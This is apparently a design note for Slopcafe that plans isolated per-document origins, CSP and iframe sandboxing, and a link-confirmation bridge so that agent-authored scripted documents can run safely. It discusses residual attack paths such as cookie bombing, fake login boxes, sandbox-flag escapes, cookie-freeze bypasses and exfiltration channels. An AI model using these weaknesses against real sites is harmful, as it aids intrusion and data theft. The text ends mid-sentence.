# Separate content domain (+ per-document origins & scripted documents) — design note

**Status: BUILT (contract 4.0), off by default, and not yet enabled on a real zone.**
Isolation is verified in Chromium 159 against a local Worker
([§14.1](#141-observed-in-a-real-browser-2026-12)). Firefox, Safari, mobile
browsers and the live Cloudflare zone are unverified, and an independent
adversarial security review has not been done. The *As built* notes in the
[implementation plan](#proposed-implementation-plan-pr-sized-slices) record where
the code differs; elsewhere this note keeps the wording it was planned in. **One Round 8 decision
has since been reversed:** a scripted version gets `allow-same-origin` only once the
operator has published it or if they wrote it
([§10.5](#105-reviewed-versions-only-supersedes-round-8s-option-a)), so wherever
this note says "every live scripted version" under Option A, read §10.5 instead. To
turn it on, follow [`cloudflare-setup.md` §15](https://github.com/Skylled/slopcafe/blob/main/docs/cloudflare-setup.md#15-per-document-content-origins-optional-ql-871).

The motivating
feature is **scripted (JS) documents**, and **per-document origins on a separate
registrable content domain (`<docid>.slopcafe.tech`)** are the security and
storage architecture for them (§1). Within the Interoperable Context initiative,
scripted documents close the gap against the labs' native artifact and site
features — including stateful interactive tools (such as a game damage
calculator) that persist small user state in `localStorage` or `IndexedDB` and
recover it on the next visit.

The whole matter — domain split with per-document origins *and* JS support —
ships as one coherent capability: the split buys nothing a user notices until
scripts turn on, though it lands incrementally behind the `CONTENT_ORIGIN` /
`ALLOW_DOCUMENT_SCRIPTS` config ladder (§5). Three constraints are **locked**
and shape the whole design:

1. **Single-domain must stay a supported deployment.** A deployer who wants one
   origin changes nothing; multi-origin content serving is opt-in and is
   *required only* for JS (§5). Static-only single-domain is the safe default and
   stays byte-identical to today.
2. **Scripted documents must NOT be forced-public.** Private and public docs are
   both scriptable from day one of this feature (decided in Round 9). This is
   the constraint that pulls the **content-origin capability token** (§6) into
   the core design rather than a follow-up — without it, the cookie boundary
   would make "private + scripted" impossible and JS would be a public-only
   tier, which we explicitly reject.
3. **Every document's content is served from its own stable origin,
   `<docid>.slopcafe.tech`.** Per-document origins are the **plan of record**,
   not an optional follow-up. Giving each document its own unguessable subdomain
   on a separate registrable domain is what makes `sandbox="allow-scripts
   allow-same-origin"` safe — unlocking per-document `localStorage` and
   `IndexedDB` for stateful scripted tools while isolating every document from
   `slopcafe.com` and from every other document (§1, §4, §9–§10).

This note follows the shape of [`vector-search-design.md`](/docs/vector-search-design):
problem → decisions → mechanics → storage & cookies → DNS/TLS → threat model →
deferred. It builds on the three-plane reframing in **GitHub issue #26**, adopts
the per-document origin architecture of
[`agent-knowledge-host-spec-PLATFORM-v2.md`](/docs/spec-platform)
§7.1 (cross-referenced in §16), and supersedes the earlier flat-domain
assumption in [`agent-knowledge-host-spec-SOLO-v1.md`](/docs/spec-solo)
§0/§5/§7 when built.

Throughout, the worked example uses `slopcafe.com` as the **app origin** and
`*.slopcafe.tech` as the **per-document content origins**, where `<docid>` is
the deterministic, DNS-safe keyed one-way HMAC label of the document's
unguessable 128-bit `public_id` (§4).

---

## Status 2026-12

*The state of the plan when work began. All the slices below are now built.*

Audited against `main` (`99b87e2`, 21 migrations, sanitizer `ammonia-v1.8`) as
Kyle picks this back up with the newly registered `slopcafe.tech` content domain
and adopts **per-document origins (`<docid>.slopcafe.tech`)** as the plan of
record (QL-871).

### Key architectural decisions in this refresh

- **Per-document origins (`<docid>.slopcafe.tech`) with keyed one-way HMAC
  labels (decided):**
  Because Slopcafe's existing `public_id` (`PUBLIC_ID_RE = /^[A-Za-z0-9_-]{22}$/`)
  is case-sensitive URL-safe base64 containing uppercase letters, `_` (illegal
  in DNS/TLS hostnames), and possible leading/trailing `-`, the subdomain label
  `<docid>` is a **keyed one-way HMAC label**:
  `docOriginLabel(public_id, ORIGIN_LABEL_KEY) = base32Lower(HMAC-SHA256(ORIGIN_LABEL_KEY, "awh-doc-origin/v1:" + public_id).slice(0, 16))`
  (128 bits → strictly 26 lowercase RFC 4648 base32 characters `/^[a-z2-7]{26}$/`,
  §4.1). It requires zero D1 schema migration, is 100% RFC 1123 & wildcard TLS
  valid, prevents `public_id` from leaking in DNS resolver logs or cleartext
  TLS SNI, and binds strictly to the route's `:id` before touching D1.
  `ORIGIN_LABEL_KEY` is a dedicated permanent secret (distinct from
  `HMAC_PEPPER`/`OPERATOR_TOKEN`) that **must never rotate**.
- **One Worker, app Custom Domain + wildcard & apex Workers Routes + HSTS
  preload (decided):** Origin isolation comes from the browser hostname
  (`<docid>.slopcafe.tech` ≠ `slopcafe.com`, and `<docA>.slopcafe.tech` ≠
  `<docB>.slopcafe.tech`), sharing D1 (`META`) and R2 (`DOCS`). Because
  Cloudflare **Workers Custom Domains do not support wildcards**, `slopcafe.com`
  stays `custom_domain = true` while `*.slopcafe.tech/*` uses a **Workers
  Route** backed by a proxied wildcard DNS record (`AAAA * → 100::`, Proxied —
  supported on all plans including Free) and covered automatically by
  Cloudflare's free **Universal SSL** first-level wildcard certificate (§4, §12).
  Because HSTS `includeSubDomains` on one doc origin does not protect sibling
  `<docid>.slopcafe.tech` hosts, the bare apex `slopcafe.tech` is also proxied
  (`AAAA @ → 100::`, Workers Route `slopcafe.tech/*`, returning opaque `404` or
  HTTPS `302` → `https://slopcafe.com`), with Always Use HTTPS (same-host
  `http://slopcafe.tech` → `https://slopcafe.tech` first), zone HSTS
  `max-age=31536000; includeSubDomains; preload`, and submission to
  **`hstspreload.org`** (§12). A zone WAF Custom Rule and Rate Limit on
  `slopcafe.tech` are **PR 2 rollout requirements** (using action **`Block`**,
  never `Managed Challenge`) so random wildcard traffic cannot exhaust the
  shared Worker request budget (§12).
- **Framed-only viewer for ALL documents — no standalone mode (decided):**
  **Every** document (static and scripted, public and private, live and
  historical) opens **only** inside the `slopcafe.com` viewer. The content
  origin serves document bytes **only** as an iframe of `slopcafe.com`
  (`Sec-Fetch-Dest: iframe` paired with `frame-ancestors https://slopcafe.com`,
  emitting `Vary: Sec-Fetch-Dest`). A top-level browser visit (`Sec-Fetch-Dest:
  document`) to `/d/:id/raw` or `/d/:id/v/:n/raw` syntactically `302`-redirects
  to `https://slopcafe.com/d/:id` (or `/d/:id/v/:n`) with any `?t=` query
  stripped and before D1; anything else (absent or other `Sec-Fetch-Dest`,
  including `HEAD`, which never carries `Sec-Fetch-Dest: iframe`/`document`)
  fails closed with opaque `404`. **"Open standalone" is removed entirely** —
  it was never an intended use case. Safari < 16.4 and old WebViews that omit
  `Sec-Fetch-Dest` get a blank `404` iframe (accepted baseline; backed by a
  `"Document not loading?"` help entry in the viewer shell that also serves
  cookie-bombed browsers, §8). API and MCP reads (`read_document`, Bearer REST
  on `slopcafe.com`) are unaffected. This closes top-level self-navigation
  across all documents (every rendered frame runs under `SHELL_CSP`'s exact
  `frame-src https://<docid>.slopcafe.tech`), eliminates the private/public
  framing split, and unifies browser storage into one partition (§4.2, §8, §10,
  §14). HTTP CSP `sandbox` stays on `/raw` as defense in depth against
  shell/header drift and non-standard clients (§8).
- **Scripted sandbox gains `allow-same-origin` (still no `allow-popups`; links
  routed through viewer):**
  Scripted versions render with `sandbox="allow-scripts allow-same-origin"` in
  **both** the iframe attribute and the defense-in-depth HTTP response CSP
  `sandbox` directive, paired with explicit `worker-src 'none'; child-src
  'none'; frame-src 'none'; object-src 'none'; manifest-src 'none'` (never
  relying on `default-src` fallback when `script-src` is set) and hardening
  headers (`Permissions-Policy` deny-all, `Origin-Agent-Cluster: ?1`,
  `Cross-Origin-Resource-Policy: same-origin`, `X-DNS-Prefetch-Control: off`)
  (§8–§9). Combining `allow-scripts` + `allow-same-origin` is safe here
  **only** because `<docid>.slopcafe.tech` is cross-site from the `slopcafe.com`
  embedder (preventing `window.frameElement` / `window.parent` sandbox escape),
  unique to that single document, and holds zero app credentials. Popups remain
  off on scripted frames (`allow-popups` stays omitted), `SHELL_CSP`'s exact
  `frame-src https://<docid>.slopcafe.tech` remains the **load-bearing control**
  that prevents framed self-navigation exfiltration (§8, §14), and outbound /
  cross-document links in scripted documents are routed safely through the
  `slopcafe.com` viewer via a strictly validated `postMessage` bridge (§9.2).
- **Any agent may publish scripted documents — operator-only opt-in dropped
  (decided in Round 6; birth-visibility rule added in Round 9):**
  Any authenticated agent (via HTTP or MCP, alongside operator writes) may
  publish a scripted version once rung 3 (`ALLOW_DOCUMENT_SCRIPTS=true`) is
  enabled (operator door opens in PR 4a; agent HTTP/MCP doors open in PR 4b
  after the Flutter mobile app renderer audit). Kyle's posture: *"I'd rather
  build the best sandbox we can achieve and just let agents rip."* **Birth-visibility
  rule (Round 9):** an **agent-authored scripted publish is ALWAYS born
  `private` (`published_ver = NULL`), whatever `DEFAULT_DOCUMENT_VISIBILITY`
  says** — even on deployments with `DEFAULT_DOCUMENT_VISIBILITY="public"`, an
  agent can never birth a public scripted v1 without explicit operator promotion.
  Visibility and publication promotion (`published_ver`, GitHub issue #43) stay
  strictly operator-only (so an agent still cannot push a scripted version live
  to anonymous readers on a public document without operator promotion — and
  because the promotion gate is now the sole human gate before anonymous
  exposure, `script_profile` is surfaced across `DocumentListing`,
  `VersionListing`, the Manage version history / Publish / visibility-flip
  controls with explicit amber `"scripted"` warnings, and the operator console /
  review queue with a profile filter; private→public flips refuse silent
  `coalesce` onto an unstaged scripted `current_ver` with `409
  scripted_version_requires_promote` and require explicit promotion first, while
  static docs keep one-click `coalesce` — decided in Round 8, §9.1), while the
  sandbox, viewer chrome, and link bridge carry the trust boundary for every
  scripted document opened by the operator or readers. Three residual risks are
  explicitly **accepted and documented**:
  (1) **cookie-jar nuisance** (`Domain=slopcafe.tech` cookie bombing >128 KB
  edge header limit from any scripted document — PSL is not a realistic fix for
  SOLO; `slopcafe.com` login stays intact; mitigated with opportunistic
  `Clear-Site-Data: "cookies"` below 128 KB, manual `slopcafe.tech` cookie
  clearing above 128 KB, a staging cookie-bomb test, and a defense-in-depth
  `Document.prototype.cookie` / `window.cookieStore` freeze prelude; confirmed
  in Round 8 under Option A so `allow-same-origin` applies to every live
  scripted version, including unpromoted private `current_ver` and promoted
  public `published_ver`, giving unpromoted agent scripts storage and the link
  bridge immediately);
  (2) **CPU-burning scripts**, which the browser sandbox cannot cap (bounded to
  the iframe's single event loop by `worker-src 'none'` and hinted separate via
  `Origin-Agent-Cluster: ?1`); and
  (3) **fake UI such as a fake login box**, contained by no network
  (`connect-src 'none'`, `webrtc 'block'`, `data:`-only `img-src`/`font-src`),
  no forms (`allow-forms` omitted + `form-action 'none'`), no popups/self-navigation,
  a **strengthened visible "Scripted document" badge** in the viewer chrome
  (naming the served version's author, HTML-escaped, also on `/d/:id/v/:n` and
  retired-slug redirect interstitials, with the agent-controlled title kept
  visually subordinate), and the link bridge's mandatory external-host
  confirmation bar (§9.1–§9.2, §11.1, §14).
- **Viewer-routed links for scripted documents, unchanged same-page anchors &
  optional fragment bridge (decided in Round 6; hardened in Round 7; confirmed
  in Round 8):**
  Scripted documents have working links without granting `allow-popups`: the
  document asks the `slopcafe.com` viewer via `postMessage` (`ns: "slopcafe.viewer"`,
  `v: 1`) to open a URL; the viewer validates exact `event.source` and exact
  `event.origin === https://<docid>.slopcafe.tech`, allows only canonical
  `https:` URLs (blocking IP literals, `localhost`, single-label hosts, trailing-dot
  `slopcafe.tech.` bypasses, `%`-encoded `APP_ORIGIN` paths, auth/admin paths
  on `APP_ORIGIN`, and raw `*.slopcafe.tech` URLs), pre-filters on recent user
  activation (`navigator.userActivation.isActive`), enforces cooldown +
  sliding-window rate limits, and opens every target via a **real user click on
  an `<a href="${parsed.href}" target="_blank" rel="noopener noreferrer">`
  element inside a fixed, non-shifting viewer chrome bar** (never `window.open()`,
  which always returns `null` under `noopener`, and protected against clickjacking
  via zero iframe layout shift, a ~700 ms Open arming delay, initial focus on
  Cancel, and ignoring Enter/Space until armed). **Mandatory `"Leaving Slopcafe
  for <parsed.host>"` confirmation** for every external host (with full
  host+path, explicit query-length and URL-fragment disclosure, a 512-char
  external URL cap, and ~30 s auto-dismiss — deleting direct-open mode to close
  silent 2 KB query exfiltration) is **decided in Round 8** (tightened Round 9,
  §9.2). If the Safari staging test shows WebKit does not propagate cross-origin
  iframe activation to `navigator.userActivation.isActive`, the activation
  pre-filter is dropped everywhere (no UA sniffing). The runtime prelude always
  emits `<!doctype html>` first so scripted HTML/Markdown documents stay in
  standards mode (`CSS1Compat`); keeping existing static HTML byte-serving
  untouched (quirks `BackCompat` vs. standards `CSS1Compat` on Markdown/scripted)
  is explicitly accepted (§9.2). **Static documents do NOT use this path** —
  they remain strictly scriptless with native `<a target="_blank" rel="noopener
  noreferrer">` links (§9.2). Same-page anchor links (`#fragment`,
  `location.hash`, `scrollIntoView()`) work **unchanged** inside the frame for
  both static and scripted documents, plus an **optional fragment bridge**
  mirrors validated fragments (`/^#[A-Za-z0-9._-]{1,127}$/`, dropping `:` and
  `/`) between the viewer URL and the frame for shareable deep links (§9.3).
- **Per-document storage (`localStorage` / `IndexedDB`) with single-partition
  & Safari caveats:** Storage is per origin (`<docid>.slopcafe.tech`), persists
  across versions of the same document, and — because every document opens only
  inside the `slopcafe.com` viewer — lives in a single consistent partition
  `(https://slopcafe.com, https://<docid>.slopcafe.tech)` with no
  framed-vs-standalone bucket split. Chrome and Firefox persist framed storage
  across restarts (permanently tied to `APP_ORIGIN`'s site and permanent
  `ORIGIN_LABEL_KEY`, requiring `try/catch` around storage access for
  third-party-cookie-blocked Chrome profiles); Safari treats third-party iframe
  storage as ephemeral across Safari quits, so durable scripted tools should
  include copy/paste JSON export/import. Draft previews at `/d/:id/v/:n` omit
  `allow-same-origin` by default so agent-pushed drafts cannot corrupt live
  state, backed by a per-origin `GET /d/:id/reset` (`Clear-Site-Data: "storage"`)
  reset route matched before the `/d/*` top-level redirect (§4.2, §10.1).
- **Cookie-free content domain (decided in Round 5, updated Rounds 6 & 8):** The
  platform never sets or reads cookies on `slopcafe.tech` (never attach
  Cloudflare Access). With operator-only scripted opt-in dropped in Round 6 and
  Option A confirmed in Round 8 (`allow-same-origin` applies to every live
  scripted version, including unpromoted private `current_ver` and promoted
  public `published_ver`), cookie-jar nuisance from any scripted document stays
  an accepted residual; automatic opportunistic `Clear-Site-Data: "cookies"`,
  manual `slopcafe.tech` cookie clearing (`slopcafe.com` untouched), a staging
  cookie-bomb test, and the defense-in-depth `Document.prototype.cookie` /
  `window.cookieStore` freeze prelude (accident prevention only, bypassable via
  `about:blank` iframes) remain the active mitigations (§11.1, §14).

### Codebase audit findings (Rounds 1–2 & Round 5)

- **Worker wrapper stack (`src/index.ts`):**
  `withAudit(wrapWithOAuth(withCors(withHeadSupport(innerHandler))))`.
  `withContentOrigin` must sit **outside `wrapWithOAuth` and `withCors`**
  (dropping `withHeadSupport` on the content branch — browsers never send
  `Sec-Fetch-Dest: iframe`/`document` on `HEAD`, so `HEAD` on content `/raw`
  fails closed `404` regardless; `withHeadSupport` remains on the app branch
  for Bearer API `HEAD`) so `*.slopcafe.tech` never
  serves `/mcp`, `/token`, `/register`, `/.well-known/oauth-*`, or CORS
  preflights — and in multi-origin mode must exact-match `APP_ORIGIN` host,
  strictly match `<docid>.slopcafe.tech` (single canonical 26-char lowercase
  base32 HMAC label), serve bare `slopcafe.tech` apex with `404` or HTTPS `302`
  → `https://slopcafe.com` (never docs or APIs; carries HSTS preload headers),
  and return opaque `404` for everything else, including multi-level subdomains,
  `*.workers.dev`, and preview URLs (§4, §12).
- **Module layout (#72):** `src/serve.ts` split into `src/serve-policy.ts`,
  `src/serve-shell.ts`, `src/serve.ts`, and `src/serve-retired-slug.ts`, plus
  `src/served-version.ts` (#43); `wrangler.toml` is gitignored
  (`wrangler.toml.example` is tracked and ships `workers_dev = true`); MCP split
  into `src/mcp.ts`, `src/mcp-apps.ts`, `src/mcp-toolset.ts`,
  `src/mcp-tools/*.ts`, and `src/mcp-app-template.html` (§13).
- **Per-version script profile:** because `H` is sanitized at write time per
  version (`src/document-write.ts`), `published_ver` and `current_ver` can
  differ, and both `POST /admin/restore` (`src/backup.ts`) and the identical-write
  no-op collapse key on the write-time sanitize step, the script profile belongs
  on `versions` (like `source_format`), not `documents`, with its own
  `sanitizer_v` stamp and included in the no-op collapse key (§9, §11).
- **Routes, #43 pinning & relative links:** four shells embed `/raw` (`/` via
  `HOMEPAGE_PUBLIC_ID`, `/d/:id`, `/s/:slug`, `/d/:id/v/:n`), while bundled
  `/docs/*` (`src/platform-docs.ts`) stays static on `slopcafe.com`; public
  `/raw` serves `published_ver` (`SERVED_VER_SQL`); `/d/:id/v/:n/raw` is
  operator-only for *both* public and private docs (so tokens need `"live" |
  "version"` scope); and sanitizer v1.6/v1.7 relative `/d/`, `/s/`, `/docs/`
  links require syntactic `302` redirects on `<docid>.slopcafe.tech` →
  `APP_ORIGIN` for `/s/*`, `/docs` / `/docs/*`, and any `/d/*` path not ending
  in `/raw` (§4, §6–§7).
- **Homepage (`/` / `HOMEPAGE_PUBLIC_ID`) & project docs (`/docs/*`,
  `src/seed-docs.ts`) compatibility audit under framed-only `/raw` (Round 5):**
  Audited `src/serve-shell.ts`, `src/index.ts`, `src/platform-docs.ts`,
  `src/seed-docs.ts`, `scripts/platform-docs.json`, and `test/e2e/` — **neither
  the homepage nor project documentation depends on standalone or top-level
  `/raw` serving** (§4.3):
  - `GET /` (`serveHomepage`, `HOMEPAGE_PUBLIC_ID` in `src/serve-shell.ts`)
    already renders a toolbar-less HTML shell on `slopcafe.com` with an
    `<iframe sandbox src="/d/${homepageId}/raw">` (never inline at top level).
    PR 2 wires `serveHomepage` alongside `/d/:id`, `/s/:slug`, and `/d/:id/v/:n`
    to frame `https://<homepageDocId>.slopcafe.tech/d/${homepageId}/raw` with
    exact `frame-src`, which sends `Sec-Fetch-Dest: iframe` and satisfies
    `frame-ancestors https://slopcafe.com` with zero breakage and unchanged `/`
    SEO (`<title>`/OG tags on the shell, no `noindex`). *(If `serveHomepage`
    were omitted when app-origin `/raw` becomes Bearer-only, `/` would show a
    404 iframe — explicitly covered and tested in PR 2.)*
  - Bundled platform documentation (`/docs`, `/docs/:name`, `/docs/:name/raw`
    in `src/platform-docs.ts`) retired the old "docs mirrored as Slopcafe
    documents" workflow in GitHub issue #4; all 22 docs in
    `scripts/platform-docs.json` compile into `src/generated/` at build time and
    stay static on `slopcafe.com` (`/docs/:name` framing same-origin
    `/docs/:name/raw`), completely unaffected by `<docid>.slopcafe.tech`.
  - The two corpus-seeded docs (`src/seed-docs.ts`:
    `slopcafe-docs-http-api-quickstart`, `slopcafe-docs-publishing-guide`) exist
    for MCP/agent reads (`read_document`, `search_documents`, `load_context_pack`,
    Bearer REST on `slopcafe.com`), and humans opening `/s/slopcafe-docs-…` load
    the normal `slopcafe.com` viewer shell — unaffected. Any legacy pre-issue-#4
    corpus docs render through the same viewer shells and syntactic link
    redirects.
  - **What *would* break:** only uncredentialed, non-iframe `curl`/HTTP scripts
    fetching `/d/:id/raw` directly in multi-origin mode (such as
    `test/e2e/published-version.sh` lines 83/89/118 or the anonymous
    `curl -I /d/:id/raw` example in `docs/http-api.md`). Single-domain mode
    stays byte-identical so existing single-domain E2E tests do not break; in
    multi-origin mode, programmatic callers use Bearer REST or MCP on
    `slopcafe.com`, direct browser hits to `<docid>.slopcafe.tech/d/:id/raw`
    redirect `302` to `https://slopcafe.com/d/:id`, and PR 2 updates
    `docs/http-api.md` + E2E coverage in lockstep (§4.3).
- **Bearer/CORS, all consumers of `H`, MCP Apps, mobile app, backup & search:**
  app-origin Bearer API reads (including `CORS_ALLOWED_ORIGINS` web clients)
  stay on `slopcafe.com` while blocking uncredentialed/cookie browser `/raw`
  renders — and add bare CSP `sandbox` (opaque, zero flags), `X-Script-Profile`
  (served version's profile), and credentialed-only `X-Doc-Current-Script-Profile`
  (writer-preflight sibling of `X-Doc-Current-Version`, naming `current_ver`'s
  profile for omit-inheritance on `PUT`) on app-origin `/raw`, `/d/:id`, and
  `/s/:slug` byte responses (both exposed in `CORS_EXPOSED_RESPONSE_HEADERS` in
  `src/cors.ts`, §3, §11.2); **every** read, source, listing, search, pack, and
  version-history envelope (`read_document` for both `rendered` and `source`,
  `/d/:id/source`, `view_document`, `DocumentListing`, `SearchHit`,
  `PackDocument`, `VersionListing`, backups, and HTTP `X-Script-Profile` /
  `X-Doc-Current-Script-Profile`) must carry `script_profile` (or
  `current_script_profile`/`published_script_profile` on document listings);
  MCP Apps (`docs/design/mcp-apps-design.md`, `view_document`) relies on
  script-free `H` for its shadow-root fallback (`on*=` handlers execute via
  `innerHTML`) and degrades scripted versions to a metadata card in PR 3 before
  any door can write scripted versions (§11.3); the **Flutter mobile app**
  (which claims `/d/*` and `/s/*` via App Links / Universal Links in
  `src/app-links.ts` and fetches `H` over Bearer `/s/:slug` & `/d/:id`) must
  have its HTML renderer audited before **PR 4b** opens agent HTTP/MCP write
  doors (§11.2); `markdown.rs` already strips `<script>` subtrees (line 150)
  but needs explicit handling for newly admitted interactive elements
  (`<canvas>`, `<dialog>`, `<button>`, `<input>`, `<select>`, `<textarea>`,
  `<option>`) plus a `converter_version()` bump (`awh-md-v2` → `awh-md-v3`) in
  PR 3; `src/backup.ts` (#9, `BACKUP_FORMAT_VERSION` `1` → `2`),
  `src/advisories.ts`, `src/audit.ts` (#62), `src/manage.ts`, and
  `src/console.ts` need per-version script profile support (§9.1, §11.2, §13).

### Decided (plan of record — all pre-implementation decisions resolved)

*All architectural and pre-implementation decisions are now **DECIDED** (zero
open decisions remain before implementation begins).*

- **Per-document origins (`<docid>.slopcafe.tech`)** are the plan of record,
  with `sandbox="allow-scripts allow-same-origin"` (in both iframe attribute and
  defense-in-depth HTTP CSP `sandbox`, omitting `allow-popups`) so scripted
  tools get per-document `localStorage` and `IndexedDB`.
- **Cookies, cookie bombing (`Domain=slopcafe.tech`) & live `allow-same-origin`
  scope — Round 5, updated Rounds 6 & 8 (formerly open decisions #1 and #9):**
  The platform never sets or reads cookies on the content domain (no
  `Set-Cookie`, never Cloudflare Access). Under **Option A (decided in Round
  8)**, `allow-same-origin` applies to **every live scripted version** —
  including unpromoted private `current_ver` and promoted public `published_ver`
  — so unpromoted agent scripts get persistent `localStorage`/`IndexedDB` and
  the `postMessage` link bridge immediately without an extra promotion step
  (historical draft previews at `/d/:id/v/:n` stay opaque by default, §10.1).
  Domain-wide cookie bombing (>128 KB edge request header limit; PSL is not a
  realistic fix for SOLO) from any scripted document stays an **accepted,
  documented residual risk**, paired with automatic opportunistic
  `Clear-Site-Data: "cookies"` whenever `contentHandler` sees a non-empty
  `Cookie` header (auto-healing sub-128 KB leaks without touching
  `localStorage`/`IndexedDB`), manual `slopcafe.tech` cookie clearing as the
  guaranteed recovery fallback (`slopcafe.com` login stays intact), a staging
  cookie-bomb test, and a defense-in-depth prelude freezing
  `Document.prototype.cookie` and `window.cookieStore` (accident prevention
  only — bypassable via `about:blank` iframes) (§11.1, §14).
- **Framed-only viewer for ALL documents — no standalone mode — Round 5
  (formerly open decision #2):** **ALL** documents (static and scripted, public
  and private, live and historical) open **only** inside the `slopcafe.com`
  viewer. `<docid>.slopcafe.tech` serves document bytes only as an iframe of
  `slopcafe.com` (`Sec-Fetch-Dest: iframe` plus `frame-ancestors
  https://slopcafe.com`). A top-level browser visit (`Sec-Fetch-Dest: document`)
  to `/d/:id/raw` or `/d/:id/v/:n/raw` syntactically `302`-redirects to
  `https://slopcafe.com/d/:id` (or `/d/:id/v/:n`) with query strings (`?t=`)
  stripped and before D1; anything else fails closed with opaque `404`. **"Open
  standalone" is removed entirely.** API and MCP reads (`read_document`, Bearer
  REST) come from `slopcafe.com` and are unaffected (§4.2, §4.3, §8, §10, §14).
- **Keyed one-way HMAC `<docid>` subdomain label — Round 5, domain-separated
  Round 9 (formerly open decision #3):** Adopt `docOriginLabel(public_id,
  ORIGIN_LABEL_KEY) = base32Lower(HMAC-SHA256(ORIGIN_LABEL_KEY,
  "awh-doc-origin/v1:" + public_id).slice(0, 16))` (128 bits → 26 lowercase
  base32 chars `/^[a-z2-7]{26}$/`), verified forward against `:id` before
  touching D1. `ORIGIN_LABEL_KEY` is a dedicated permanent secret (distinct from
  `HMAC_PEPPER`/`OPERATOR_TOKEN`) that **must never rotate** (§4.1, §5).
- **Proxied bare `slopcafe.tech` apex + HSTS preload — Round 5 (formerly open
  decision #4):** Provision a proxied apex `AAAA @ → 100::` with Worker route
  `slopcafe.tech/*` returning opaque `404` or HTTPS `302` →
  `https://slopcafe.com`, Always Use HTTPS (`http://slopcafe.tech` →
  `https://slopcafe.tech` same-host first), zone HSTS `max-age=31536000;
  includeSubDomains; preload`, and submission to **`hstspreload.org`** (§12).
- **Any agent may publish scripted documents — Round 6, birth-visibility rule
  Round 9 (operator-only scripted opt-in dropped):** Any authenticated agent
  (via HTTP or MCP in PR 4b, alongside operator writes in PR 4a) may publish
  scripted versions once `ALLOW_DOCUMENT_SCRIPTS=true` (rung 3) is enabled —
  *"I'd rather build the best sandbox we can achieve and just let agents rip."*
  **Rule:** an **agent-authored scripted publish is ALWAYS born `private`
  (`published_ver = NULL`), whatever `DEFAULT_DOCUMENT_VISIBILITY` says**
  (operator-authored `POST /admin/documents` may still pass explicit
  `visibility: "public"` or follow `DEFAULT_DOCUMENT_VISIBILITY`). `visibility`
  and `promote` (`published_ver`, GitHub issue #43) remain operator-only so
  agents still cannot push scripted drafts live to anonymous open-web readers
  without promotion. Accepted residual risks:
  (1) **cookie-jar nuisance from any document**, (2) **CPU-burning scripts**
  (uncappable by the browser sandbox), and (3) **fake UI such as a fake login
  box** (contained by no network, no forms, no popups/self-navigation, a
  **strengthened visible "Scripted document" badge** in the viewer chrome, and
  the link bridge's host-disclosure notice) (§9.1, §11.1, §14).
- **Explicit promotion before private→public flip on an unstaged scripted
  version — Round 8 (formerly open decision #10b):** Flipping a document from
  private to public when `published_ver IS NULL` and `current_ver` is `scripted`
  refuses silent `coalesce` (`409 scripted_version_requires_promote` / Manage
  UI notice) and requires the operator to promote that version explicitly first
  (plus an amber `.notice.warn` naming `"scripted"` on the visibility flip
  whenever the staged target version is scripted). Static docs
  (`coalesce(published_ver, current_ver)` is `static`) keep the existing
  one-click `coalesce` unchanged. Kyle: *"Explicit is fine for now. We can
  always change it later if it becomes a hassle in real-world usage."* The
  lighter alternative (one-click `coalesce` with an amber warning and required
  explicit confirmation checkbox/flag) is recorded as a possible later
  relaxation (§9.1, §17).
- **Viewer-routed links for scripted documents — Round 6, hardened Round 7,
  confirmed Round 8 (`postMessage` bridge; dead-link limitation removed;
  formerly open decision #10a):** Scripted frames keep `allow-popups` OFF;
  instead, the document asks the `slopcafe.com` viewer via `postMessage`
  (`ns: "slopcafe.viewer"`, `v: 1`) to open a URL. The viewer validates exact
  `event.source === iframe.contentWindow` and exact `event.origin ===
  https://<docid>.slopcafe.tech` (never `"null"`, never `"*"`), allows only
  canonical `https:` URLs (blocking IP literals, `localhost`, single-label
  hosts, trailing-dot `slopcafe.tech.` bypasses, `%`-encoded `APP_ORIGIN`
  paths, auth/admin paths on `APP_ORIGIN`, and raw `*.slopcafe.tech` URLs),
  pre-filters on recent user activation (`navigator.userActivation.isActive`),
  enforces cooldown + sliding-window rate limiting, and opens every target via a
  **real user click on an `<a href="${parsed.href}" target="_blank"
  rel="noopener noreferrer">` in a fixed, non-shifting viewer chrome bar**
  (never `window.open()`, which always returns `null` under `noopener`, and
  hardened against click-jacking with zero iframe layout shift, a ~700 ms Open
  arming delay, initial focus on Cancel, and ignoring Enter/Space until armed).
  **Mandatory `"Leaving Slopcafe for <parsed.host>"` confirmation** for every
  external host (showing full host + path + explicit query length + URL fragment
  disclosure, auto-dismissing after ~30 s, deleting direct-open mode) and the
  **512-character cap on external URLs** are **decided as written in Round 8**
  (tightened Round 9; if the Safari staging test fails to propagate cross-origin
  iframe activation, drop the `navigator.userActivation.isActive` pre-filter
  everywhere rather than UA-sniffing). **Static documents do NOT use this path**
  (they stay strictly scriptless with native `<a target="_blank" rel="noopener
  noreferrer">` links) (§9.2).
- **Same-page anchor links unchanged + optional fragment bridge — Round 6,
  tightened Round 7:** Same-page anchor links (`#fragment`, `location.hash`,
  `scrollIntoView()`, `:target`) work **unchanged** inside the frame for both
  static and scripted documents. An **optional fragment bridge** mirrors
  validated fragments (`/^#[A-Za-z0-9._-]{1,127}$/`, dropping `:` and `/` to
  block `#:~:text=…` and path-like strings) between the frame and the viewer's
  URL (`history.replaceState` hash-only) for shareable deep links, and passes
  the viewer's initial `#fragment` to the frame on load — validated identically
  to links (exact `source`/`origin`, strict syntax/length allowlist, recent user
  activation, rate limiting) (§9.3).

- **JS & interactive HTML scope — DECIDED in Round 9 (formerly open decision
  #1):** Inline `<script>` only (`script-src 'unsafe-inline'`, never `'self'`,
  paired with explicit `worker-src 'none'; child-src 'none'`): **no `<script
  type="module">`, no `'unsafe-eval'`, and no `'wasm-unsafe-eval'`**. Admit the
  six interactive HTML elements alongside `<script>` — **`<button>`, `<input>`,
  `<select>` (with `<option>`/`<optgroup>` children), `<textarea>`, `<canvas>`,
  `<dialog>`**; keep **`on*=` inline event handlers stripped** (require
  `<script>` + `addEventListener`, which also defends `#doc-fallback`'s
  `innerHTML` path, §11.3); **no forms** (`<form>` stays stripped, `allow-forms`
  stays omitted, `form-action 'none'` stays enforced — calculators using
  `<input>`/`<button>` + `addEventListener` do not need `allow-forms`, §9.1).
  *(A trusted-libraries allowlist is tracked separately in QL-874 and is out of
  scope for this pass.)*
- **Network policy on scripted docs — DECIDED in Round 9 (formerly open
  decision #2):** **`connect-src 'none'`** (blocking `fetch`/XHR/`WebSocket`/
  `EventSource`/`sendBeacon`), paired with `webrtc 'block'` where supported,
  `X-DNS-Prefetch-Control: off`, and `'self'` dropped from `img-src`/`font-src`
  (`img-src data:; font-src data:`) — not "zero exfiltration"; residual channels
